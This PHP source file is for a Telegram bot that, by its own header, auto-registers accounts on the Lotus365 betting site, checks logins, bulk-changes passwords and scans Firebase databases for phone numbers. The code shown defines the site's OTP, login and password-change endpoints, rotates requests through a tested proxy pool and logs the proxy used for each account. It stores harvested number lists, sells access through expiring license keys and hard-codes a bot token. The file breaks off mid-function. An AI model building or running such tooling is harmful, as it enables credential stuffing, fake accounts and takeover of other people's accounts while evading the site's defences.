<?php
/**
 * Lotus365 Auto Register + Live Login Checker + Bulk Change Password + Bulk Number vs 5k+ Firebase Scanner Bot
 * Exact Live Flow: PENDING -> OTP SENDING -> OTP SENT -> SUCCESS
 */

define('BOT_TOKEN', '9113726778:AAHXnZaSt006ZT9zIo6f4xGWd7rgXQ1NE40');
define('API_BASE', 'https://api.telegram.org/bot' . BOT_TOKEN . '/');
define('WELCOME_IMAGE_URL', '');

// Yahan apni NUMERIC Telegram User ID daalein (sirf numbers)
define('ADMIN_ID', 8447852036);
define('LOG_CHAT', 0);
define('DATA_DIR', __DIR__ . '/data');
define('PROXIES_FILE', DATA_DIR . '/proxies.txt');
define('PROXY_LOGIN_LOG_FILE', 'proxy_login_log.json');

define('LOTUS_SEND_OTP', 'https://click11.hurry2.net/api/send-otp');
define('LOTUS_REGISTER', 'https://click11.hurry2.net/api/registration');
define('LOTUS_LOGIN', 'https://click11.hurry2.net/api/user-login');
define('LOTUS_CHANGE_PASSWORD', 'https://click11.hurry2.net/api/change-my-password');
define('SITE_REFER_URL', 'https://www.lotus365.bio');

define('PAGE_SIZE', 100);
define('MAX_DEVICES_PER_RUN', 0); // 0 = UNLIMITED
define('BATCH_SIZE', 100);
define('FB_SCAN_CONCURRENCY', 25); // 1k+ Firebase URLs ke liye fast parallel scan batch size
define('FB_MATCH_CONCURRENCY', 80); // 5k+ Firebase URLs fast live scan ke liye batch size
define('FB_MSG_LIMIT', 500);
define('PROGRESS_INTERVAL', 1.5);
define('JOIN_CACHE_TTL', 20);
define('PROXY_CHECK_TIMEOUT', 1.5);
define('PROXY_CHECK_CONCURRENCY', 150);
define('WORKER_SECRET', 'wsec_' . hash('sha256', BOT_TOKEN . '|lotus365_v2'));

@mkdir(DATA_DIR, 0755, true);
ignore_user_abort(true);
set_time_limit(0);
@ini_set('memory_limit', '-1');

if (!defined('BOT_LIB_ONLY')) {
    header('Content-Type: application/json');
    echo '{"ok":true}';
    if (function_exists('fastcgi_finish_request')) fastcgi_finish_request();
    else { while (ob_get_level()) ob_end_flush(); flush(); }
}

function isAdmin($uid) {
    return (int)$uid > 0 && (int)$uid === (int)ADMIN_ID;
}

function loadJson($name, $default = []) {
    $p = DATA_DIR . '/' . $name;
    if (!file_exists($p)) return $default;
    $fp = @fopen($p, 'r'); if (!$fp) return $default;
    flock($fp, LOCK_SH); $d = stream_get_contents($fp);
    flock($fp, LOCK_UN); fclose($fp);
    $j = json_decode($d, true); return $j === null ? $default : $j;
}

function saveJson($name, $data) {
    $p = DATA_DIR . '/' . $name;
    $fp = @fopen($p, 'c+'); if (!$fp) return false;
    flock($fp, LOCK_EX); ftruncate($fp, 0); rewind($fp);
    fwrite($fp, json_encode($data, JSON_PRETTY_PRINT|JSON_UNESCAPED_SLASHES|JSON_UNESCAPED_UNICODE));
    fflush($fp); flock($fp, LOCK_UN); fclose($fp); return true;
}

function tg($method, $params = []) {
    static $ch = null; if ($ch === null) $ch = curl_init();
    curl_setopt_array($ch, [
        CURLOPT_URL => API_BASE . $method,
        CURLOPT_RETURNTRANSFER => true, CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => json_encode($params),
        CURLOPT_HTTPHEADER => ['Content-Type: application/json'],
        CURLOPT_TIMEOUT => 15, CURLOPT_CONNECTTIMEOUT => 4,
        CURLOPT_SSL_VERIFYPEER => false,
    ]);
    return json_decode(curl_exec($ch), true);
}

function ensureSideMenuCommands() {
    $flag_file = DATA_DIR . '/commands_set_lotus_flow_v3.flag';
    if (file_exists($flag_file)) return;
    $commands = [
        ['command' => 'start', 'description' => '🚀 Start Bot'],
        ['command' => 'fbcheck', 'description' => '🔥 Scan Numbers in 5k+ Firebase'],
        ['command' => 'addproxy', 'description' => '🌐 Proxy Manager'],
        ['command' => 'login', 'description' => '🔐 Check Login (Numbers/File)'],
        ['command' => 'changepass', 'description' => '🔁 Change Password (Bulk)'],
        ['command' => 'acc', 'description' => '💼 Account Manager'],
        ['command' => 'exportnums', 'description' => '📥 Export Unique Numbers'],
        ['command' => 'reset', 'description' => '🧹 Reset Temp Data'],
        ['command' => 'key', 'description' => '🔑 Enter Access Key'],
    ];
    $res = tg('setMyCommands', ['commands' => $commands]);
    if (!empty($res['ok'])) {
        tg('setChatMenuButton', ['menu_button' => ['type' => 'commands']]);
        @file_put_contents($flag_file, date('Y-m-d H:i:s'));
    }
}

function utf16_len($s) {
    if (function_exists('mb_convert_encoding')) return (int)(strlen(mb_convert_encoding($s, 'UTF-16LE', 'UTF-8')) / 2);
    return strlen($s);
}

function math_font($t) {
    static $m = null;
    if ($m === null) { $m = []; for ($i=0;$i<26;$i++){ $m[chr(65+$i)]=mb_chr(0x1D63C+$i,'UTF-8'); $m[chr(97+$i)]=mb_chr(0x1D656+$i,'UTF-8'); } }
    return strtr($t, $m);
}

function build_parts($parts, $bold = true, $uc = true, $bq = true) {
    $text = ''; $ents = []; $off = 0;
    foreach ($parts as $p) {
        $disp = (string)$p[0]; $etype = $p[2] ?? null;
        $isUrl = (bool)preg_match('#https?://#i', trim($disp));
        $isPhoneOnly = (bool)preg_match('#^[6-9]\d{9}$#', trim($disp));
        $skipStyle = $isUrl || $isPhoneOnly || $etype;
        if ($uc && !$skipStyle) $disp = mb_strtoupper($disp, 'UTF-8');
        if (!$skipStyle) $disp = math_font($disp);

        $len = utf16_len($disp);
        if ($etype) $ents[] = ['type'=>$etype,'offset'=>$off,'length'=>$len];
        elseif ($bold && $disp !== '') $ents[] = ['type'=>'bold','offset'=>$off,'length'=>$len];
        $text .= $disp; $off += $len;
    }
    if ($bq && $text !== '') $ents[] = ['type'=>'blockquote','offset'=>0,'length'=>utf16_len($text)];
    return [$text, $ents];
}

function send_premium($chat_id, $parts, $kb = null, $bq = true) {
    list($text, $ents) = build_parts($parts, true, true, $bq);
    $p = ['chat_id'=>$chat_id,'text'=>$text,'entities'=>$ents,'disable_web_page_preview'=>true];
    if ($kb) $p['reply_markup'] = $kb;
    return tg('sendMessage', $p);
}

function edit_premium($chat_id, $mid, $parts, $kb = null) {
    list($text, $ents) = build_parts($parts, true, true, true);
    $p = ['chat_id'=>$chat_id,'message_id'=>$mid,'text'=>$text,'entities'=>$ents,'disable_web_page_preview'=>true];
    if ($kb) $p['reply_markup'] = $kb;
    return tg('editMessageText', $p);
}

function sendDocument($chat_id, $filePath, $caption = '') {
    $ch = curl_init(API_BASE . 'sendDocument');
    curl_setopt_array($ch, [
        CURLOPT_RETURNTRANSFER => true, CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => [
            'chat_id' => $chat_id,
            'document' => new CURLFile($filePath, 'text/plain', basename($filePath)),
            'caption' => $caption, 'parse_mode' => 'HTML'
        ],
        CURLOPT_TIMEOUT => 60, CURLOPT_SSL_VERIFYPEER => false,
    ]);
    return json_decode(curl_exec($ch), true);
}

/* ================= PROXY & LOGIN TRACKER ================= */

function normalizeProxyLine($line, $defaultScheme = 'http') {
    $s = trim((string)$line, " \t\n\r\0\x0B\"',;");
    if ($s === '') return null;

    if (preg_match('#^(https?|socks4|socks5|socks5h)://#i', $s)) {
        $parsed = @parse_url($s);
        if (!$parsed || empty($parsed['host']) || empty($parsed['port'])) return null;
        return [
            'raw' => $s,
            'scheme' => strtolower($parsed['scheme']),
            'host' => $parsed['host'],
            'port' => (int)$parsed['port'],
            'user' => isset($parsed['user']) ? urldecode($parsed['user']) : '',
            'pass' => isset($parsed['pass']) ? urldecode($parsed['pass']) : '',
        ];
    }

    if (strpos($s, '@') !== false) {
        [$cred, $addr] = explode('@', $s, 2);
        if (preg_match('/^([a-zA-Z0-9._-]+):(\d+)$/', $addr, $m)) {
            $u = ''; $p = '';
            if (strpos($cred, ':') !== false) [$u, $p] = explode(':', $cred, 2);
            return ['raw' => $s, 'scheme' => $defaultScheme, 'host' => $m[1], 'port' => (int)$m[2], 'user' => $u, 'pass' => $p];
        }
        return null;
    }

    if (preg_match('/^([a-zA-Z0-9.-]+):(\d+):([^:\s]+):(.+)$/', $s, $m)) {
        return ['raw' => $s, 'scheme' => $defaultScheme, 'host' => $m[1], 'port' => (int)$m[2], 'user' => $m[3], 'pass' => $m[4]];
    }

    if (preg_match('/^([a-zA-Z0-9.-]+):(\d+)$/', $s, $m)) {
        return ['raw' => $s, 'scheme' => $defaultScheme, 'host' => $m[1], 'port' => (int)$m[2], 'user' => '', 'pass' => ''];
    }

    return null;
}

function extractProxiesFromText($text) {
    $text = (string)$text;
    if ($text === '') return [];
    $found = [];
    foreach (preg_split('/\r\n|\r|\n/', $text) as $line) {
        $trim = trim($line);
        if ($trim === '' || $trim[0] === '#') continue;
        $norm = normalizeProxyLine($trim);
        if ($norm && !isset($found[$norm['raw']])) $found[$norm['raw']] = $norm['raw'];
    }
    return array_values($found);
}

function loadSavedProxies() {
    if (!file_exists(PROXIES_FILE)) return [];
    $content = @file_get_contents(PROXIES_FILE);
    if ($content === false || trim($content) === '') return [];
    return extractProxiesFromText($content);
}

function saveProxiesList(array $proxies, $append = false) {
    $cleanList = [];
    foreach ($proxies as $p) {
        $norm = normalizeProxyLine($p);
        if ($norm) $cleanList[$norm['raw']] = $norm['raw'];
    }
    $finalList = array_values($cleanList);

    $fp = @fopen(PROXIES_FILE, 'c+');
    if (!$fp) return 0;
    flock($fp, LOCK_EX);

    $existing = [];
    if ($append) {
        $raw = stream_get_contents($fp);
        if ($raw !== false && trim($raw) !== '') {
            foreach (extractProxiesFromText($raw) as $ep) $existing[$ep] = $ep;
        }
    }
    foreach ($finalList as $np) $existing[$np] = $np;

    $merged = array_values($existing);
    $out = empty($merged) ? '' : (implode("\n", $merged) . "\n");
    ftruncate($fp, 0); rewind($fp); fwrite($fp, $out); fflush($fp); flock($fp, LOCK_UN); fclose($fp);
    return count($merged);
}

function clearSavedNumbersFile($uid) {
    $f = accountsFile($uid);
    $fp = @fopen($f, 'c+');
    if ($fp) {
        flock($fp, LOCK_EX); ftruncate($fp, 0); rewind($fp); fflush($fp); flock($fp, LOCK_UN); fclose($fp);
    } elseif (file_exists($f)) {
        @unlink($f);
    }
}

function clearAllSavedProxies($uid = null) {
    $fp = @fopen(PROXIES_FILE, 'c+');
    if (!$fp) {
        if (file_exists(PROXIES_FILE)) @unlink(PROXIES_FILE);
    } else {
        flock($fp, LOCK_EX); ftruncate($fp, 0); rewind($fp); fflush($fp); flock($fp, LOCK_UN); fclose($fp);
    }
    if ($uid !== null && (int)$uid > 0) clearSavedNumbersFile((int)$uid);
    return true;
}

function getNextProxyFromPool($offset = 0) {
    static $pool = null;
    static $cursor = 0;
    if ($pool === null) $pool = loadSavedProxies();
    if (empty($pool)) return null;
    $idx = ($cursor + (int)$offset) % count($pool);
    if ($idx < 0) $idx += count($pool);
    $cursor = ($cursor + 1) % count($pool);
    return $pool[$idx];
}

function applyProxyToCurl($ch, $proxyStr = null) {
    if (!$proxyStr) return;
    $p = normalizeProxyLine($proxyStr);
    if (!$p) return;

    curl_setopt($ch, CURLOPT_PROXY, $p['host'] . ':' . $p['port']);
    if ($p['scheme'] === 'socks5' || $p['scheme'] === 'socks5h') {
        curl_setopt($ch, CURLOPT_PROXYTYPE, CURLPROXY_SOCKS5_HOSTNAME);
    } elseif ($p['scheme'] === 'socks4') {
        curl_setopt($ch, CURLOPT_PROXYTYPE, CURLPROXY_SOCKS4);
    } else {
        curl_setopt($ch, CURLOPT_PROXYTYPE, CURLPROXY_HTTP);
    }
    if ($p['user'] !== '' || $p['pass'] !== '') {
        curl_setopt($ch, CURLOPT_PROXYUSERPWD, $p['user'] . ':' . $p['pass']);
    }
}

function formatProxyLabelForLog($proxyStr) {
    if (!$proxyStr || trim((string)$proxyStr) === '') return 'DIRECT';
    $p = normalizeProxyLine($proxyStr);
    return $p ? ($p['host'] . ':' . $p['port']) : trim((string)$proxyStr);
}

function recordIdProxyLogin($uid, $idOrPhone, $proxyStr) {
    $uidKey = (string)(int)$uid;
    $idKey = trim((string)$idOrPhone);
    if ($idKey === '') return;

    $pxLabel = formatProxyLabelForLog($proxyStr);
    $nowStr = date('Y-m-d H:i:s');

    $p = DATA_DIR . '/' . PROXY_LOGIN_LOG_FILE;
    $fp = @fopen($p, 'c+');
    if (!$fp) return;
    flock($fp, LOCK_EX);

    $raw = stream_get_contents($fp);
    $db = ($raw !== false && trim($raw) !== '') ? (json_decode($raw, true) ?: []) : [];
    if (!isset($db[$uidKey]) || !is_array($db[$uidKey])) $db[$uidKey] = [];
    if (!isset($db[$uidKey][$idKey]) || !is_array($db[$uidKey][$idKey])) $db[$uidKey][$idKey] = [];

    $foundIdx = null;
    foreach ($db[$uidKey][$idKey] as $idx => $item) {
        if (($item['proxy'] ?? '') === $pxLabel) { $foundIdx = $idx; break; }
    }

    if ($foundIdx !== null) {
        $db[$uidKey][$idKey][$foundIdx]['last_seen'] = $nowStr;
        $db[$uidKey][$idKey][$foundIdx]['count'] = (int)($db[$uidKey][$idKey][$foundIdx]['count'] ?? 1) + 1;
    } else {
        $db[$uidKey][$idKey][] = ['proxy' => $pxLabel, 'first_seen' => $nowStr, 'last_seen' => $nowStr, 'count' => 1];
    }

    ftruncate($fp, 0); rewind($fp);
    fwrite($fp, json_encode($db, JSON_PRETTY_PRINT|JSON_UNESCAPED_SLASHES|JSON_UNESCAPED_UNICODE));
    fflush($fp); flock($fp, LOCK_UN); fclose($fp);
}

function getUserProxyLoginLog($uid) {
    $db = loadJson(PROXY_LOGIN_LOG_FILE, []);
    $uidKey = (string)(int)$uid;
    return (isset($db[$uidKey]) && is_array($db[$uidKey])) ? $db[$uidKey] : [];
}

function handleProxyLoginLogView($uid, $chat_id) {
    $logs = getUserProxyLoginLog($uid);
    if (empty($logs)) {
        send_premium($chat_id, [
            ['ℹ️', null], [" ABHI TAK KISI ID/NUMBER KA PROXY LOGIN LOG SAVE NAHI HUA HAI.", null],
        ], proxySubMenuKeyboard());
        return;
    }

    $summaryLines = [];
    $fullLines = [];
    foreach ($logs as $idKey => $pxList) {
        if (!is_array($pxList) || empty($pxList)) continue;
        $pxNames = [];
        foreach ($pxList as $entry) {
            $pxName = $entry['proxy'] ?? 'DIRECT';
            $cnt = (int)($entry['count'] ?? 1);
            $last = $entry['last_seen'] ?? '';
            $pxNames[] = $pxName;
            $fullLines[] = "ID: {$idKey} | IP: {$pxName} | Logins: {$cnt}" . ($last !== '' ? " | Last: {$last}" : "");
        }
        $summaryLines[] = "• {$idKey} → " . implode(', ', $pxNames);
    }

    $totalIds = count($logs);
    $preview = array_slice($summaryLines, 0, 35);
    send_premium($chat_id, [
        ['📋', null], [" ID / NUMBER WISE PROXY LOGIN LOG ($totalIds)\n\n", null],
        [implode("\n", $preview), null],
    ], proxySubMenuKeyboard());

    if (!empty($fullLines)) {
        $tmpFile = DATA_DIR . '/proxy_login_log_' . (int)$uid . '_' . time() . '.txt';
        file_put_contents($tmpFile, implode("\n", $fullLines) . "\n");
        sendDocument($chat_id, $tmpFile, "📄 <b>Full Proxy Login Log ($totalIds IDs)</b>");
        @unlink($tmpFile);
    }
}

function testProxiesChunkFast(array $chunk, $timeout = PROXY_CHECK_TIMEOUT) {
    $working = [];
    $nonWorking = [];
    if (empty($chunk)) return ['working' => $working, 'non_working' => $nonWorking];

    $mh = curl_multi_init();
    $hs = [];
    foreach ($chunk as $idx => $px) {
        $ch = curl_init(SITE_REFER_URL . '/');
        curl_setopt_array($ch, [
            CURLOPT_RETURNTRANSFER => true, CURLOPT_FOLLOWLOCATION => true, CURLOPT_MAXREDIRS => 1,
            CURLOPT_NOBODY => true, CURLOPT_HTTPHEADER => browserHeaders(false),
            CURLOPT_TIMEOUT => $timeout, CURLOPT_CONNECTTIMEOUT => min(1.0, (float)$timeout),
            CURLOPT_SSL_VERIFYPEER => false,
        ]);
        applyProxyToCurl($ch, $px);
        curl_multi_add_handle($mh, $ch);
        $hs[$idx] = [$px, $ch];
    }

    $active = null;
    do {
        $mrc = curl_multi_exec($mh, $active);
        if ($active) curl_multi_select($mh, 0.02);
    } while ($active && $mrc == CURLM_OK);

    foreach ($hs as [$px, $ch]) {
        $code = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
        $curlErr = curl_errno($ch);
        curl_multi_remove_handle($mh, $ch);
        curl_close($ch);
        if ($curlErr === 0 && $code > 0 && $code < 500) $working[] = $px;
        else $nonWorking[] = $px;
    }
    curl_multi_close($mh);
    return ['working' => $working, 'non_working' => $nonWorking];
}

function handleCheckProxies($uid, $chat_id) {
    $proxies = loadSavedProxies();
    if (empty($proxies)) {
        send_premium($chat_id, [['❌', null], [" PROXY POOL KHALI HAI.", null]], proxySubMenuKeyboard());
        return;
    }

    $total = count($proxies);
    $startTime = time();
    $checkedCount = 0;
    $working = [];
    $nonWorking = [];
    $lastEdit = 0.0;

    $prog = send_premium($chat_id, [
        ['⚡', null], [" LIVE PROXY SCANNING... [⏱ 00:00]\n\n", null],
        ['📌', null], [" PROGRESS: 0/$total", null],
    ], cancelKeyboard());
    $progId = $prog['result']['message_id'] ?? null;

    foreach (array_chunk($proxies, PROXY_CHECK_CONCURRENCY) as $chunk) {
        $st = getState($uid);
        if (!empty($st['cancelled'])) break;

        $chunkRes = testProxiesChunkFast($chunk, PROXY_CHECK_TIMEOUT);
        foreach ($chunkRes['working'] as $wPx) $working[] = $wPx;
        foreach ($chunkRes['non_working'] as $nwPx) $nonWorking[] = $nwPx;
        $checkedCount += count($chunk);

        $nowF = microtime(true);
        if ($progId && (($nowF - $lastEdit) >= PROGRESS_INTERVAL || $checkedCount >= $total)) {
            $lastEdit = $nowF;
            $elapsed = max(0, time() - $startTime);
            $timerStr = sprintf('%02d:%02d', floor($elapsed / 60), $elapsed % 60);
            edit_premium($chat_id, $progId, [
                ['⚡', null], [" LIVE PROXY SCANNING... [⏱ $timerStr]\n\n", null],
                ['📌', null], [" PROGRESS: {$checkedCount}/{$total}\n", null],
                ['🟢', null], [" WORKING: " . count($working) . " | ", null],
                ['🔴', null], [" DEAD: " . count($nonWorking), null],
            ], cancelKeyboard());
        }
    }

    if (!empty($working)) saveProxiesList($working, false);
    if ($progId) @tg('deleteMessage', ['chat_id' => $chat_id, 'message_id' => $progId]);

    send_premium($chat_id, [
        ['📊', null], [" PROXY SCAN COMPLETE\n\n", null],
        ['🟢', null], [" WORKING: " . count($working) . "\n", null],
        ['🔴', null], [" DEAD: " . count($nonWorking) . "\n", null],
        ['💾', null], [" SAVED NOW: " . count(loadSavedProxies()), null],
    ], proxySubMenuKeyboard());
}

function proxySubMenuKeyboard() {
    return [
        'keyboard' => [
            [
                ['text' => math_font('ADD NEW PROXY'), 'style' => 'success'],
                ['text' => math_font('CHECK PROXY'), 'style' => 'primary'],
            ],
            [
                ['text' => math_font('REMOVE ALL PROXY'), 'style' => 'danger'],
                ['text' => math_font('PROXY LOGIN LOG'), 'style' => 'primary'],
            ],
            [['text' => math_font('CANCEL'), 'style' => 'danger']],
        ],
        'resize_keyboard' => true,
    ];
}

function accSubMenuKeyboard() {
    return [
        'keyboard' => [
            [
                ['text' => math_font('CREATE ACCOUNT'), 'style' => 'success'],
                ['text' => math_font('MY ACCOUNTS'), 'style' => 'primary'],
            ],
            [
                ['text' => math_font('RESTORE ACCOUNTS'), 'style' => 'success'],
                ['text' => math_font('CUSTOM PASS'), 'style' => 'primary'],
            ],
            [['text' => math_font('CANCEL'), 'style' => 'danger']],
        ],
        'resize_keyboard' => true,
    ];
}

function handleAccMenu($uid, $chat_id) {
    setState($uid, ['step' => 'acc_menu']);
    $ac = getAccountCount($uid);
    $activePass = getUserCustomPassword($uid);
    $passDisplay = $activePass !== '' ? $activePass : 'NOT SET';
    send_premium($chat_id, [
        ['💼', null], [" ACCOUNT MANAGER\n\n", null],
        ['📊', null], [" SAVED ACCOUNTS: $ac\n", null],
        ['🔑', null], [" CUSTOM PASS: ", null], [$passDisplay, null, 'code'],
    ], accSubMenuKeyboard());
}

function handleAddProxyStart($uid, $chat_id) {
    $currCount = count(loadSavedProxies());
    setState($uid, ['step' => 'proxy_menu']);
    send_premium($chat_id, [
        ['🌐', null], [" PROXY MANAGER\n\n", null],
        ['📦', null], [" SAVED PROXIES: $currCount\n\n", null],
        ["EK OPTION CHUNEIN:\n• ADD NEW PROXY\n• CHECK PROXY\n• REMOVE ALL PROXY\n• PROXY LOGIN LOG", null],
    ], proxySubMenuKeyboard());
}

function handleAddNewProxyPrompt($uid, $chat_id) {
    setState($uid, ['step' => 'awaiting_proxy_input']);
    send_premium($chat_id, [
        ['➕', null], [" ADD NEW PROXY\n\n", null],
        ["APNI PROXIES KI .TXT FILE BHEJEIN YA PASTE KAREIN (ip:port / ip:port:user:pass).", null],
    ], cancelKeyboard());
}

function handleRemoveAllProxies($uid, $chat_id) {
    clearAllSavedProxies($uid);
    clearState($uid);
    send_premium($chat_id, [
        ['🗑️', null], [" ALL PROXIES & SAVED NUMBERS REMOVED!", null],
    ], mainMenuKeyboard($uid));
}

function saveIncomingProxies($uid, $chat_id, $rawText, $sourceLabel = 'TEXT') {
    $parsed = extractProxiesFromText($rawText);
    if (empty($parsed)) {
        send_premium($chat_id, [['❌', null], [" KOI VALID PROXY NAHI MILI ($sourceLabel).", null]], cancelKeyboard());
        return;
    }
    $totalSaved = saveProxiesList($parsed, true);
    clearState($uid);
    send_premium($chat_id, [
        ['✅', null], [" PROXIES SAVED ($sourceLabel)! TOTAL: $totalSaved", null],
    ], mainMenuKeyboard($uid));
}

function handleAddProxyTextInput($uid, $chat_id, $text) { saveIncomingProxies($uid, $chat_id, $text, 'TEXT'); }

function handleAddProxyFileInput($uid, $chat_id, $fileId) {
    $content = downloadTelegramFileContent($fileId);
    if ($content === null) {
        send_premium($chat_id, [['❌', null], [' PROXY FILE DOWNLOAD FAILED.', null]], cancelKeyboard());
        return;
    }
    saveIncomingProxies($uid, $chat_id, $content, 'FILE');
}

/* ================= LIFETIME CUSTOM PASSWORD ================= */

function getUserCustomPassword($uid) {
    $db = loadJson('custom_passwords.json', []);
    $val = $db[(string)$uid] ?? '';
    return is_string($val) ? trim($val) : '';
}

function setUserCustomPassword($uid, $password) {
    $db = loadJson('custom_passwords.json', []);
    $pass = trim((string)$password);
    if ($pass === '') {
        return '';
    }
    $db[(string)$uid] = $pass;
    saveJson('custom_passwords.json', $db);
    return $pass;
}

function handleCustomPassStart($uid, $chat_id) {
    $current = getUserCustomPassword($uid);
    setState($uid, ['step' => 'awaiting_custom_pass']);
    $currLabel = $current !== '' ? $current : 'NOT SET';
    send_premium($chat_id, [
        ['🔑', null], [" CUSTOM PASSWORD\n\n", null],
        ["CURRENT: ", null], [$currLabel, null, 'code'],
        ["\n\nSIRF APNA NEW PASSWORD BHEJEIN (KUCH AUR LIKHNE KI ZAROORAT NAHI HAI):", null],
    ], cancelKeyboard());
}

function handleCustomPassInput($uid, $chat_id, $text) {
    $pass = trim((string)$text);
    if ($pass === '') {
        send_premium($chat_id, [['❌', null], [' PASSWORD KHALI NAHI HO SAKTA. SIRF PASSWORD BHEJEIN:', null]], cancelKeyboard());
        return;
    }
    $saved = setUserCustomPassword($uid, $pass);
    clearState($uid);
    send_premium($chat_id, [
        ['✅', null], [" PASSWORD SAVED (LIFETIME): ", null], [$saved, null, 'code'],
    ], mainMenuKeyboard($uid));
}

/* ================= RESTORE, EXPORT & RESET ================= */

function handleRestoreStart($uid, $chat_id) {
    setState($uid, ['step' => 'awaiting_restore_files']);
    send_premium($chat_id, [
        ['♻️', null], [" RESTORE ACCOUNTS FROM TXT FILES\n\n", null],
        ["PURANI .TXT FILES BHEJEIN AUR KHATAM HONE PAR 'DONE' LIKHEIN.", null],
    ], cancelKeyboard());
}

function handleRestoreFileInput($uid, $chat_id, $fileId, $fileName = '') {
    $content = downloadTelegramFileContent($fileId);
    if ($content === null) {
        send_premium($chat_id, [['❌', null], [' FILE READ FAILED.', null]], cancelKeyboard());
        return;
    }
    $phones = extractPhonesFromText($content);
    if (empty($phones)) {
        send_premium($chat_id, [['❌', null], [' FILE ME KOI VALID NUMBER NAHI MILA.', null]], cancelKeyboard());
        return;
    }
    foreach ($phones as $p) {
        if (!isPhoneRegistered($uid, $p)) saveAccount($uid, $p, 'RESTORED');
    }
    send_premium($chat_id, [
        ['✅', null], [" MERGED: " . ($fileName ?: 'file.txt') . " | TOTAL SAVED: " . getAccountCount($uid) . "\nAUR FILE BHEJEIN YA 'DONE' LIKHEIN.", null],
    ], cancelKeyboard());
}

function handleRestoreDone($uid, $chat_id) {
    clearState($uid);
    send_premium($chat_id, [
        ['🎉', null], [" RESTORE COMPLETE! TOTAL ACCOUNTS: " . getAccountCount($uid), null],
    ], mainMenuKeyboard($uid));
}

function collectUniqueNumbersFromExistingFiles($uid) {
    $unique = [];
    $filesScanned = 0;
    $f = accountsFile($uid);
    if (file_exists($f)) {
        $filesScanned++;
        foreach (extractPhonesFromText((string)@file_get_contents($f)) as $ph) $unique[$ph] = true;
    }
    return ['numbers' => array_keys($unique), 'files_scanned' => $filesScanned];
}

function handleExportUniqueNumbers($uid, $chat_id) {
    $res = collectUniqueNumbersFromExistingFiles($uid);
    $numbers = $res['numbers'];
    if (empty($numbers)) {
        send_premium($chat_id, [['❌', null], [" KOI NUMBER NAHI MILA.", null]], mainMenuKeyboard($uid));
        return;
    }
    $tmpFile = DATA_DIR . '/all_numbers_' . (int)$uid . '_' . time() . '.txt';
    file_put_contents($tmpFile, implode("\n", $numbers) . "\n");
    sendDocument($chat_id, $tmpFile, "📥 <b>Unique Numbers Exported (" . count($numbers) . ")</b>");
    @unlink($tmpFile);
}

function handleResetCommand($uid, $chat_id) {
    clearState($uid);
    clearUserManualPage($uid);
    @unlink(DATA_DIR . '/terminal_' . (int)$uid . '.json');
    @unlink(DATA_DIR . '/userpage_' . (int)$uid . '.json');
    send_premium($chat_id, [
        ['🧹', null], [" TEMP DATA RESET COMPLETE! ACCOUNTS & PROXIES SAFE.", null],
    ], mainMenuKeyboard($uid));
}

/* ================= KEY & DURATION SYSTEM ================= */

function parseDurationToSeconds($raw) {
    $s = strtolower(trim((string)$raw));
    if ($s === '' || in_array($s, ['unlimited', 'perm', 'permanent', 'life', 'lifetime', '0', 'inf'])) {
        return ['seconds' => null, 'label' => 'UNLIMITED'];
    }
    if (!preg_match('/^(\d+)\s*(m|min|mins|minute|minutes|h|hr|hrs|hour|hours|d|day|days|w|wk|wks|week|weeks)$/i', $s, $m)) {
        return null;
    }
    $val = (int)$m[1];
    if ($val <= 0) return null;
    $unit = strtolower($m[2][0]);
    if ($unit === 'm') return ['seconds' => $val * 60, 'label' => $val . ' MINUTE(S)'];
    if ($unit === 'h') return ['seconds' => $val * 3600, 'label' => $val . ' HOUR(S)'];
    if ($unit === 'd') return ['seconds' => $val * 86400, 'label' => $val . ' DAY(S)'];
    if ($unit === 'w') return ['seconds' => $val * 604800, 'label' => $val . ' WEEK(S)'];
    return null;
}

function formatRemainingTime($expiresAt) {
    if ($expiresAt === null) return 'UNLIMITED';
    $diff = (int)$expiresAt - time();
    if ($diff <= 0) return 'EXPIRED';
    $days = floor($diff / 86400);
    $hours = floor(($diff % 86400) / 3600);
    $mins = floor(($diff % 3600) / 60);
    $secs = $diff % 60;
    $parts = [];
    if ($days > 0) $parts[] = $days . 'd';
    if ($hours > 0) $parts[] = $hours . 'h';
    if ($mins > 0) $parts[] = $mins . 'm';
    if ($days === 0 && $hours === 0) $parts[] = $secs . 's';
    return implode(' ', $parts);
}

function getKeysDb() { return loadJson('keys.json', []); }
function saveKeysDb($db) { return saveJson('keys.json', $db); }

function createAccessKey($customKey, $durationRaw) {
    $parsed = parseDurationToSeconds($durationRaw);
    if ($parsed === null) return ['ok' => false, 'error' => 'INVALID DURATION (USE: 30m, 2h, 1d, 7d, 30d, OR UNLIMITED)'];

    $code = strtoupper(trim((string)$customKey));
    if ($code === '' || in_array($code, ['AUTO', 'RANDOM', 'GEN'])) {
        $code = 'L365-' . strtoupper(bin2hex(random_bytes(4)));
    } else {
        $code = preg_replace('/[^A-Z0-9_-]/', '', $code);
        if (strlen($code) < 3 || strlen($code) > 40) {
            return ['ok' => false, 'error' => 'KEY LENGTH MUST BE 3-40 CHARS (A-Z, 0-9, _, -)'];
        }
    }

    $db = getKeysDb();
    if (isset($db[$code])) {
        return ['ok' => false, 'error' => 'KEY ALREADY EXISTS: ' . $code];
    }

    $db[$code] = [
        'key' => $code,
        'duration_sec' => $parsed['seconds'],
        'duration_label' => $parsed['label'],
        'created_at' => time(),
        'activated_at' => null,
        'expires_at' => null,
        'assigned_to' => null,
        'active' => true,
    ];
    saveKeysDb($db);
    return ['ok' => true, 'entry' => $db[$code]];
}

function deleteAccessKey($code) {
    $code = strtoupper(trim((string)$code));
    $db = getKeysDb();
    if (!isset($db[$code])) return false;
    unset($db[$code]);
    saveKeysDb($db);
    return true;
}

function redeemAccessKey($uid, $code) {
    $code = strtoupper(trim((string)$code));
    $db = getKeysDb();
    if (!isset($db[$code])) {
        return ['ok' => false, 'msg' => 'INVALID KEY. CHECK AND TRY AGAIN.'];
    }
    $entry = $db[$code];
    if (empty($entry['active'])) {
        return ['ok' => false, 'msg' => 'THIS KEY IS INACTIVE / DELETED.'];
    }

    $now = time();
    if ($entry['expires_at'] !== null && $now >= (int)$entry['expires_at']) {
        unset($db[$code]);
        saveKeysDb($db);
        return ['ok' => false, 'msg' => 'THIS KEY HAS EXPIRED.'];
    }

    if ($entry['assigned_to'] !== null && (int)$entry['assigned_to'] !== (int)$uid) {
        return ['ok' => false, 'msg' => 'THIS KEY IS ALREADY USED BY ANOTHER USER.'];
    }

    if ($entry['activated_at'] === null) {
        $entry['activated_at'] = $now;
        $entry['assigned_to'] = (int)$uid;
